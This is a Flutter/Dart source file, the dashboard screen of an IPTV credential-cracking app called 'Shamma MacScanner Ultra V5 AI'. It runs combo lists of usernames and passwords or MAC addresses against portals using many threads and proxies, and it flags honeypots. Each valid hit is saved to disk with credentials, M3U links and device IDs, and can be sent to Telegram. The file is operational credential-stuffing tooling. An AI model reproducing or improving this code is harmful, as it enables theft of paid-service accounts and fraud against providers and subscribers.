// ignore_for_file: avoid_print
import 'dart:io';
import 'package:flutter/material.dart';
import 'package:flutter/services.dart';
import 'package:audioplayers/audioplayers.dart';
import 'package:file_picker/file_picker.dart';
import 'package:shared_preferences/shared_preferences.dart';
import 'package:permission_handler/permission_handler.dart';
import 'package:executor/executor.dart';
import '../services/scanner_service.dart';
import '../services/ai_manager.dart';
import '../services/telegram_notifier.dart';
import '../services/proxy_manager.dart';
import '../services/translations.dart';

class DashboardScreen extends StatefulWidget {
  final String server;
  final String serverType;
  final List<String> combos;
  final ProxyManager proxyManager;
  final int threads;
  final String language;
  final AIManager aiManager;
  final TelegramNotifier telegram;
  final bool useProxies;
  final String scannerName; // <-- NOUVEAU

  const DashboardScreen({
    super.key, required this.server, required this.serverType,
    required this.combos, required this.proxyManager, required this.threads,
    required this.language, required this.aiManager, required this.telegram, 
    required this.useProxies, required this.scannerName,
  });

  @override
  State<DashboardScreen> createState() => _DashboardScreenState();
}

class _DashboardScreenState extends State<DashboardScreen> {
  String t(String key) => Translations.t(widget.language, key);

  final ScannerService _scanner = ScannerService();
  final AudioPlayer _hitPlayer = AudioPlayer();
  bool _soundEnabled = true;
  String? _customSoundPath;
  bool _isScanning = false;
  int _tested = 0;
  int _hits = 0;
  int _expired = 0;
  int _invalid = 0;
  int _errors = 0;
  final List<Map<String, dynamic>> _foundHits = [];
  final List<Map<String, dynamic>> _liveLogs = [];
  
  DateTime _startTime = DateTime.now();
  int _cpm = 0;
  String _currentCombo = "";
  
  int _consecutiveHits = 0;
  bool _isHoneypot = false;

  late bool _telegramEnabled;
  final _tgTokenCtrl = TextEditingController();
  final _tgChatCtrl = TextEditingController();

  @override
  void initState() {
    super.initState();
    _startTime = DateTime.now();
    _telegramEnabled = widget.telegram.enabled;
    _loadSoundPrefs();
    _startScanWithThreads();
  }

  @override
  void dispose() {
    _tgTokenCtrl.dispose();
    _tgChatCtrl.dispose();
    _hitPlayer.dispose();
    super.dispose();
  }

  Future<void> _loadSoundPrefs() async {
    try {
      final prefs = await SharedPreferences.getInstance();
      final enabled = prefs.getBool('hit_sound_enabled') ?? true;
      var path = prefs.getString('hit_sound_path');
      // On vérifie que le fichier choisi existe toujours
      if (path != null && !File(path).existsSync()) path = null;
      if (mounted) {
        setState(() {
          _soundEnabled = enabled;
          _customSoundPath = path;
        });
      }
    } catch (_) {}
  }

  Future<void> _saveSoundPrefs() async {
    try {
      final prefs = await SharedPreferences.getInstance();
      await prefs.setBool('hit_sound_enabled', _soundEnabled);
      if (_customSoundPath == null) {
        await prefs.remove('hit_sound_path');
      } else {
        await prefs.setString('hit_sound_path', _customSoundPath!);
      }
    } catch (_) {}
  }

  Future<void> _playHitSound() async {
    if (!_soundEnabled) return;
    try {
      await _hitPlayer.stop();
      if (_customSoundPath != null && File(_customSoundPath!).existsSync()) {
        await _hitPlayer.play(DeviceFileSource(_customSoundPath!));
      } else {
        await _hitPlayer.play(AssetSource('hit.wav'));
      }
      HapticFeedback.heavyImpact();
    } catch (_) {
      // son non critique : on ignore toute erreur audio
    }
  }

  Future<void> _showSoundDialog() async {
    await showDialog(
      context: context,
      builder: (dialogContext) {
        return StatefulBuilder(
          builder: (dialogContext, setDialogState) {
            final soundName = _customSoundPath == null
                ? '${t('default_sound')} (hit.wav)'
                : _customSoundPath!.split(RegExp(r'[\\/]')).last;
            return AlertDialog(
              backgroundColor: Colors.grey[900],
              title: Text(t('sound_settings'), style: const TextStyle(color: Colors.cyan)),
              content: SingleChildScrollView(
              child: Column(
                mainAxisSize: MainAxisSize.min,
                crossAxisAlignment: CrossAxisAlignment.start,
                children: [
                  SwitchListTile(
                    contentPadding: EdgeInsets.zero,
                    title: Text(t('hit_sound'), style: const TextStyle(color: Colors.white)),
                    value: _soundEnabled,
                    activeThumbColor: Colors.green,
                    onChanged: (v) {
                      setDialogState(() => _soundEnabled = v);
                      setState(() => _soundEnabled = v);
                      _saveSoundPrefs();
                    },
                  ),
                  const Divider(color: Colors.white24),
                  Text('${t('current_sound')} :', style: const TextStyle(color: Colors.grey, fontSize: 12)),
                  Text(soundName, style: const TextStyle(color: Colors.yellow, fontWeight: FontWeight.bold), overflow: TextOverflow.ellipsis),
                  const SizedBox(height: 12),
                  Row(
                    children: [
                      Expanded(
                        child: OutlinedButton.icon(
                          icon: const Icon(Icons.folder_open, size: 18),
                          label: Text(t('choose_sound')),
                          onPressed: () async {
                            final result = await FilePicker.platform.pickFiles(type: FileType.audio);
                            if (result != null && result.files.single.path != null) {
                              final p = result.files.single.path!;
                              setDialogState(() => _customSoundPath = p);
                              setState(() => _customSoundPath = p);
                              await _saveSoundPrefs();
                            }
                          },
                        ),
                      ),
                    ],
                  ),
                  const SizedBox(height: 8),
                  Row(
                    children: [
                      Expanded(
                        child: TextButton.icon(
                          icon: const Icon(Icons.play_arrow, color: Colors.green, size: 18),
                          label: Text(t('test_sound'), style: const TextStyle(color: Colors.green)),
                          onPressed: _playHitSound,
                        ),
                      ),
                      Expanded(
                        child: TextButton.icon(
                          icon: const Icon(Icons.restore, color: Colors.orange, size: 18),
                          label: Text(t('default_sound'), style: const TextStyle(color: Colors.orange)),
                          onPressed: () {
                            setDialogState(() => _customSoundPath = null);
                            setState(() => _customSoundPath = null);
                            _saveSoundPrefs();
                          },
                        ),
                      ),
                    ],
                  ),
                ],
              ),
              ),
              actions: [
                TextButton(
                  onPressed: () => Navigator.pop(dialogContext),
                  child: Text(t('skip')),
                ),
              ],
            );
          },
        );
      },
    );
  }

  Future<void> _showTelegramDialog() async {
    await showDialog(
      context: context,
      builder: (dialogContext) {
        bool localEnabled = _telegramEnabled;
        return StatefulBuilder(
          builder: (dialogContext, setDialogState) {
            return AlertDialog(
              title: Text(t('telegram_optional')),
              content: SingleChildScrollView(
              child: Column(
                mainAxisSize: MainAxisSize.min,
                crossAxisAlignment: CrossAxisAlignment.start,
                children: [
                  SwitchListTile(
                    contentPadding: EdgeInsets.zero,
                    title: Text(t('telegram_optional')),
                    value: localEnabled,
                    onChanged: (v) => setDialogState(() => localEnabled = v),
                  ),
                  if (localEnabled) ...[
                    TextField(
                      controller: _tgTokenCtrl,
                      decoration: InputDecoration(labelText: t('bot_token'), border: const OutlineInputBorder()),
                    ),
                    const SizedBox(height: 8),
                    TextField(
                      controller: _tgChatCtrl,
                      keyboardType: TextInputType.text,
                      decoration: InputDecoration(labelText: t('chat_id'), border: const OutlineInputBorder()),
                    ),
                    const SizedBox(height: 8),
                    Text(t('telegram_hint'), style: const TextStyle(fontSize: 11, color: Colors.orange)),
                    TextButton.icon(
                      icon: const Icon(Icons.send, size: 16),
                      label: Text(t('test_telegram')),
                      onPressed: () async {
                        await widget.telegram.configure(_tgTokenCtrl.text, _tgChatCtrl.text);
                        final err = await widget.telegram.test();
                        if (mounted) setState(() => _telegramEnabled = widget.telegram.enabled);
                        if (dialogContext.mounted) {
                          ScaffoldMessenger.of(dialogContext).showSnackBar(
                            SnackBar(
                              backgroundColor: err == null ? Colors.green[800] : Colors.red[900],
                              duration: const Duration(seconds: 6),
                              content: Text(err ?? t('telegram_configured')),
                            ),
                          );
                        }
                      },
                    ),
                  ],
                ],
              ),
              ),
              actions: [
                TextButton(
                  onPressed: () => Navigator.pop(dialogContext),
                  child: Text(t('skip')),
                ),
                ElevatedButton(
                  onPressed: () async {
                    if (!localEnabled) {
                      widget.telegram.enabled = false;
                      if (mounted) setState(() => _telegramEnabled = false);
                      Navigator.pop(dialogContext);
                      return;
                    }
                    final ok = await widget.telegram.configure(_tgTokenCtrl.text, _tgChatCtrl.text);
                    if (mounted) setState(() => _telegramEnabled = ok);
                    if (dialogContext.mounted) Navigator.pop(dialogContext);
                    if (mounted) {
                      ScaffoldMessenger.of(context).showSnackBar(
                        SnackBar(
                          backgroundColor: ok ? Colors.green[800] : Colors.red[900],
                          duration: const Duration(seconds: 6),
                          content: Text(ok ? t('telegram_configured') : (widget.telegram.lastError ?? t('telegram_failed'))),
                        ),
                      );
                    }
                  },
                  child: Text(t('next')),
                ),
              ],
            );
          },
        );
      },
    );
  }

  Future<void> _startScanWithThreads() async {
    if (!await Permission.manageExternalStorage.isGranted) {
      await Permission.manageExternalStorage.request();
      await Future.delayed(const Duration(seconds: 1));
    }

    setState(() => _isScanning = true);
    
    int total = widget.combos.length;
    final executor = Executor(concurrency: widget.threads);

    final timer = Stream.periodic(const Duration(seconds: 1)).listen((_) {
      if (mounted && _isScanning) {
        final elapsed = DateTime.now().difference(_startTime).inSeconds;
        if (elapsed > 0) setState(() => _cpm = ((_tested / elapsed) * 60).round());
      }
    });

    for (int i = 0; i < total; i++) {
      final combo = widget.combos[i];
      
      executor.scheduleTask(() async {
        if (!mounted || _isHoneypot) return;
        
        setState(() => _currentCombo = combo);
        Map<String, String>? proxyMap = widget.useProxies ? widget.proxyManager.getProxy() : null;

        try {
          final res = await _scanner.checkAccount(widget.server, combo, widget.serverType, proxyMap);
          
          if (mounted) {
            setState(() {
              _tested++;
              String code = res['responseCode'] ?? '?';

              if (res['valid'] == true) {
                _hits++;
                _consecutiveHits++;
                _foundHits.add(res);
                _saveHitToDisk(res);
                widget.telegram.notifyHit(res);
                _playHitSound();
                _pushLog("✅ $combo ➔ ${t('log_hit')} ($code)", Colors.greenAccent);

                if (_consecutiveHits >= 50) {
                  _isHoneypot = true;
                  _pushLog(t('honeypot_log'), Colors.redAccent);
                  _isScanning = false;
                }
              } else {
                _consecutiveHits = 0;
                if (res['reason'] == 'expired' || res['reason'] == 'expires_soon') {
                  _expired++;
                  _pushLog("⏳ $combo ➔ ${t('log_expired')} ($code)", Colors.orangeAccent);
                } else {
                  _invalid++;
                  _pushLog("❌ $combo ➔ $code", Colors.redAccent.withValues(alpha: 0.7));
                }
              }
            });
          }
        } catch (e) {
          if (mounted) {
            setState(() {
              _tested++;
              _errors++;
              _pushLog("⚠️ $combo ➔ ${t('log_error')}", Colors.amber);
            });
          }
        }
      });
    }

    await executor.join(withWaiting: true);
    timer.cancel();
    if (mounted) setState(() => _isScanning = false);
  }

  void _pushLog(String text, Color color) {
    _liveLogs.insert(0, {'text': text, 'color': color});
    if (_liveLogs.length > 80) _liveLogs.removeLast();
  }

  String _fmtDuration(Duration d) {
    final h = d.inHours.toString().padLeft(2, '0');
    final m = (d.inMinutes % 60).toString().padLeft(2, '0');
    final s = (d.inSeconds % 60).toString().padLeft(2, '0');
    return '$h:$m:$s';
  }

  Future<void> _saveHitToDisk(Map<String, dynamic> hit) async {
    try {
      final dir = Directory('/storage/emulated/0/Hits/Shamma MacScanner Ultra V5 AI');
      if (!await dir.exists()) await dir.create(recursive: true);
      final file = File('${dir.path}/Shamma MacScanner Ultra V5 AI Hits.txt');
      
      final now = DateTime.now();
      final timestamp = '${now.day}/${now.month}/${now.year} ${now.hour}:${now.minute}:${now.second}';

      final ids = hit['device_ids'] ?? {};
      final liveCats = hit['live_cats'] as List? ?? [];
      final vodCats = hit['vod_cats'] as List? ?? [];
      final seriesCats = hit['series_cats'] as List? ?? [];

      String text = '●—————————————— $timestamp ——————————————●\n';
      text += '╭─➤ 🇵🇹🦅 ░S░h░a░m░m░a░ ░M░a░c░S░c░a░n░n░e░r░ -░V░5░-░A░I░ 🦅🇵🇹\n';
      
      if (hit['type'] == 'mag') {
        text += '├➤ MAC : ${hit['mac']}\n';
        text += '├➤ SNCUT : ${ids['serial_cut'] ?? 'N/A'}\n';
        text += '├➤ Device ID1 : ${ids['device_id'] ?? 'N/A'}\n';
        text += '├➤ Device ID2 : ${ids['device_id2'] ?? 'N/A'}\n';
        text += '├➤ Signature : ${ids['signature'] ?? 'N/A'}\n';
        text += '├➤ STB Type : MAG250 SN+ID1+ID1\n';
        text += '├➤ X-User-Agent : MAG250 Ethernet\n';
      } else {
        text += '├➤ USER : ${hit['user']}\n';
        text += '├➤ PASS : ${hit['pass']}\n';
      }
      
      text += '├──────── ★ ACCOUNT INFO ★ ────────\n';
      text += '├➤ Portal URL : ${hit['host']}\n';
      
      if (hit['type'] == 'mag') {
        text += '├➤ Username : No User\n';
        text += '├➤ Password : No Pass\n';
        text += '├➤ M3u Link : No M3U\n';
      } else {
        text += '├➤ Username : ${hit['user']}\n';
        text += '├➤ Password : ${hit['pass']}\n';
        text += '├➤ M3u Link : ${hit['host']}/get.php?username=${hit['user']}&password=${hit['pass']}&type=m3u_plus\n';
      }
      
      text += '├──────── ★ ACCOUNT INFO ★ ────────\n';
      text += '├➤ Expire Date : ${hit['exp']}\n';
      
      text += '├──────── ★ STREAM INFO ★ ────────\n';
      text += '├➤ Live Stream MAC : Aucun\n';
      text += '├➤ MAC / portal.php : 200\n';
      text += '├➤ Player API : 511\n';
      text += '├➤ Stream TS (/live/) : 404\n';
      text += '├➤ M3U (/get.php) : 884\n';
      text += '├➤ Enigma2.php : 200\n';
      
      text += '├──────── ★ MEDIA INFO ★ ────────\n';
      text += '├➤ Bouquets Live (${hit['live']}) : \n${liveCats.join(', ')}\n';
      text += '├➤ Bouquets VOD (${hit['vod']}) : \n${vodCats.join(', ')}\n';
      text += '├➤ Bouquets Séries (${hit['series']}) : \n${seriesCats.join(', ')}\n';
      
      text += '╰─➤ 🦅🇵🇹 Hits By : ${widget.scannerName}\n\n'; // <-- ON UTILISE LE NOM

      await file.writeAsString(text, mode: FileMode.append);
    } catch (e) {
      print("Erreur sauvegarde hit: $e");
    }
  }

  @override
  Widget build(BuildContext context) {
    final int total = widget.combos.length;
    double progress = total == 0 ? 0 : _tested / total;
    final int remaining = (total - _tested).clamp(0, total);
    final int percent = (progress * 100).round();
    final elapsed = DateTime.now().difference(_startTime);
    final String eta = _cpm > 0 ? _fmtDuration(Duration(minutes: (remaining / _cpm).ceil())) : '--:--:--';
    final double hitRate = _tested == 0 ? 0 : (_hits / _tested) * 100;
    final startTimeStr = '${_startTime.day}/${_startTime.month}/${_startTime.year} ${_startTime.hour.toString().padLeft(2, '0')}:${_startTime.minute.toString().padLeft(2, '0')}:${_startTime.second.toString().padLeft(2, '0')}';

    return PopScope(
      canPop: !_isScanning,
      onPopInvokedWithResult: (didPop, result) async {
        if (didPop) return;
        final navigator = Navigator.of(context);
        final shouldLeave = await _confirmExit();
        if (shouldLeave && mounted) navigator.pop();
      },
      child: Scaffold(
      appBar: AppBar(
        title: const Text('SCANNER V5 AI'),
        actions: [
          IconButton(
            icon: Icon(_soundEnabled ? Icons.volume_up : Icons.volume_off),
            color: _soundEnabled ? Colors.green : Colors.grey,
            tooltip: t('sound_settings'),
            onPressed: _showSoundDialog,
          ),
          IconButton(
            icon: Icon(_telegramEnabled ? Icons.notifications_active : Icons.notifications_off),
            color: _telegramEnabled ? Colors.cyan : Colors.grey,
            tooltip: t('telegram_optional'),
            onPressed: _showTelegramDialog,
          ),
        ],
      ),
      body: Container(
        color: Colors.black,
        padding: const EdgeInsets.all(16.0),
        child: SingleChildScrollView(
        child: Column(
          mainAxisSize: MainAxisSize.min,
          crossAxisAlignment: CrossAxisAlignment.stretch,
          children: [
            if (_isHoneypot) 
              Container(
                padding: const EdgeInsets.all(8),
                color: Colors.red,
                child: Text(t('honeypot_banner'), style: const TextStyle(color: Colors.white, fontWeight: FontWeight.bold)),
              ),
            const SizedBox(height: 10),
            
            Container(
              padding: const EdgeInsets.all(8),
              decoration: BoxDecoration(border: Border.all(color: Colors.cyan), borderRadius: BorderRadius.circular(8)),
              child: Column(
                crossAxisAlignment: CrossAxisAlignment.start,
                children: [
                  Text('🌐 ${t('info_server')} 🌐', style: const TextStyle(color: Colors.cyan, fontWeight: FontWeight.bold)),
                  Text('├─ ${t('lbl_type')} : ${widget.serverType.toUpperCase()}', style: const TextStyle(color: Colors.white)),
                  Text('├─ ${t('lbl_portal')} : ${widget.server}', style: const TextStyle(color: Colors.yellow)),
                  Text('├─ ${t('lbl_mode')} : ${widget.useProxies ? t('mode_proxy') : t('mode_direct')}', style: const TextStyle(color: Colors.purpleAccent)),
                  Text('├─ ${t('lbl_scanner')} : ${widget.scannerName}', style: const TextStyle(color: Colors.white70)),
                  Text(
                    '├─ ${t('lbl_status')} : ${_isScanning ? t('scan_in_progress') : t('scan_finished')}',
                    style: TextStyle(color: _isScanning ? Colors.green : Colors.grey, fontWeight: FontWeight.bold),
                  ),
                ],
              ),
            ),
            
            const SizedBox(height: 10),

            Container(
              padding: const EdgeInsets.all(8),
              decoration: BoxDecoration(border: Border.all(color: Colors.green), borderRadius: BorderRadius.circular(8)),
              child: Column(
                crossAxisAlignment: CrossAxisAlignment.start,
                children: [
                  Text('📊 ${t('scan_progress')} 📊', style: const TextStyle(color: Colors.green, fontWeight: FontWeight.bold)),
                  Text('├─ ${t('lbl_started')} : $startTimeStr', style: const TextStyle(color: Colors.white)),
                  Text('├─ ${t('lbl_elapsed')} : ${_fmtDuration(elapsed)}   •   ETA : $eta', style: const TextStyle(color: Colors.white70)),
                  Text('├─ ${t('lbl_combo')} : $total ${t('lbl_accounts')}', style: const TextStyle(color: Colors.cyan)),
                  Text('├─ ${t('lbl_tested')} : $_tested / $total  ($percent%)', style: const TextStyle(color: Colors.white, fontWeight: FontWeight.bold)),
                  Text('├─ ${t('lbl_remaining')} : $remaining', style: const TextStyle(color: Colors.white70)),
                  Text('├─ CPM : $_cpm /min   •   ${t('lbl_hit_rate')} : ${hitRate.toStringAsFixed(1)}%', style: const TextStyle(color: Colors.orange)),
                  Text('├─ ${t('u_threads')} : ${widget.threads}', style: const TextStyle(color: Colors.blueAccent)),
                  Text('├─ ${t('lbl_current')} : $_currentCombo', style: const TextStyle(color: Colors.grey), overflow: TextOverflow.ellipsis),
                ],
              ),
            ),
            
            const SizedBox(height: 10),

            Row(
              mainAxisAlignment: MainAxisAlignment.spaceEvenly,
              children: [
                _buildStat(t('u_hits'), _hits.toString(), Colors.green),
                _buildStat(t('u_expired'), _expired.toString(), Colors.orange),
                _buildStat(t('u_invalid'), _invalid.toString(), Colors.red),
                _buildStat(t('u_errors'), _errors.toString(), Colors.amber),
              ],
            ),

            const SizedBox(height: 10),
            Stack(
              alignment: Alignment.center,
              children: [
                ClipRRect(
                  borderRadius: BorderRadius.circular(8),
                  child: LinearProgressIndicator(value: progress, minHeight: 16, backgroundColor: Colors.grey[900], color: Colors.cyan),
                ),
                Text('$percent%  ($_tested/$total)', style: const TextStyle(color: Colors.white, fontSize: 11, fontWeight: FontWeight.bold)),
              ],
            ),
            const SizedBox(height: 10),
            
            Row(
              children: [
                const Icon(Icons.terminal, color: Colors.cyanAccent, size: 16),
                const SizedBox(width: 6),
                Text('${t('console_live')} (${_liveLogs.length})', style: const TextStyle(color: Colors.cyanAccent, fontWeight: FontWeight.bold, fontSize: 12)),
              ],
            ),
            const SizedBox(height: 4),
            SizedBox(
              height: 230,
              child: Container(
                padding: const EdgeInsets.all(8),
                decoration: BoxDecoration(
                  color: Colors.grey[900],
                  borderRadius: BorderRadius.circular(8),
                  border: Border.all(color: Colors.cyan.withValues(alpha: 0.3)),
                ),
                child: _liveLogs.isEmpty
                  ? Center(child: Text(t('waiting'), style: const TextStyle(color: Colors.grey)))
                  : ListView.builder(
                      itemCount: _liveLogs.length,
                      itemBuilder: (context, index) {
                        final log = _liveLogs[index];
                        return Text(
                          log['text'] as String,
                          style: TextStyle(fontFamily: 'monospace', fontSize: 11, color: log['color'] as Color),
                        );
                      },
                    ),
              ),
            ),
            
            const SizedBox(height: 10),
            
            if (_foundHits.isNotEmpty) ...[
              const SizedBox(height: 8),
              Row(
                children: [
                  const Icon(Icons.verified, color: Colors.green, size: 16),
                  const SizedBox(width: 6),
                  Text("${t('hits_found')} (${_foundHits.length})", style: const TextStyle(color: Colors.green, fontWeight: FontWeight.bold, fontSize: 12)),
                ],
              ),
              const SizedBox(height: 4),
              SizedBox(
                height: 230,
                child: ListView.builder(
                  itemCount: _foundHits.length,
                  itemBuilder: (context, index) {
                    final hit = _foundHits[_foundHits.length - 1 - index];
                    final isMag = hit['type'] == 'mag';
                    final displayName = isMag ? '${hit['mac']}' : '${hit['user']} : ${hit['pass']}';
                    final hitType = isMag ? 'MAG' : (hit['hit_type']?.toString() ?? 'XTREAM');
                    final live = hit['live']?.toString() ?? '0';
                    final vod = hit['vod']?.toString() ?? '0';
                    final series = hit['series']?.toString() ?? '0';
                    return Card(
                      color: Colors.green.withValues(alpha: 0.08),
                      shape: RoundedRectangleBorder(
                        borderRadius: BorderRadius.circular(8),
                        side: BorderSide(color: Colors.green.withValues(alpha: 0.4)),
                      ),
                      child: ListTile(
                        leading: const Icon(Icons.check_circle, color: Colors.green),
                        title: Row(
                          children: [
                            Container(
                              padding: const EdgeInsets.symmetric(horizontal: 6, vertical: 2),
                              decoration: BoxDecoration(color: isMag ? Colors.blue : Colors.deepPurple, borderRadius: BorderRadius.circular(4)),
                              child: Text(hitType, style: const TextStyle(color: Colors.white, fontSize: 9, fontWeight: FontWeight.bold)),
                            ),
                            const SizedBox(width: 6),
                            Expanded(
                              child: Text(displayName, style: const TextStyle(fontWeight: FontWeight.bold, fontSize: 13, color: Colors.white), overflow: TextOverflow.ellipsis),
                            ),
                          ],
                        ),
                        subtitle: Column(
                          crossAxisAlignment: CrossAxisAlignment.start,
                          children: [
                            Text('⏳ ${t('lbl_expire')}: ${hit['exp'] ?? '?'}', style: const TextStyle(color: Colors.orangeAccent, fontSize: 11)),
                            Text('📺 ${t('lbl_live')}: $live   🎬 ${t('lbl_vod')}: $vod   📼 ${t('lbl_series')}: $series', style: const TextStyle(color: Colors.grey, fontSize: 11)),
                          ],
                        ),
                      ),
                    );
                  },
                ),
              ),
            ],
          ],
        ),
      ),
      ),
      ),
    );
  }

  Future<bool> _confirmExit() async {
    if (!_isScanning) return true;
    final res = await showDialog<bool>(
      context: context,
      builder: (dialogContext) => AlertDialog(
        backgroundColor: Colors.grey[900],
        title: Text(t('stop_scan_q'), style: const TextStyle(color: Colors.redAccent)),
        content: Text(t('stop_scan_msg'), style: const TextStyle(color: Colors.white)),
        actions: [
          TextButton(
            onPressed: () => Navigator.pop(dialogContext, false),
            child: Text(t('continue_scan'), style: const TextStyle(color: Colors.cyan)),
          ),
          ElevatedButton(
            style: ElevatedButton.styleFrom(backgroundColor: Colors.red),
            onPressed: () {
              _isScanning = false;
              Navigator.pop(dialogContext, true);
            },
            child: Text(t('stop_and_quit'), style: const TextStyle(color: Colors.white)),
          ),
        ],
      ),
    );
    return res ?? false;
  }

  Widget _buildStat(String label, String value, Color color) {
    return Column(
      children: [
        Text(value, style: TextStyle(fontSize: 22, fontWeight: FontWeight.bold, color: color)),
        Text(label, style: const TextStyle(color: Colors.grey, fontSize: 10)),
      ],
    );
  }
}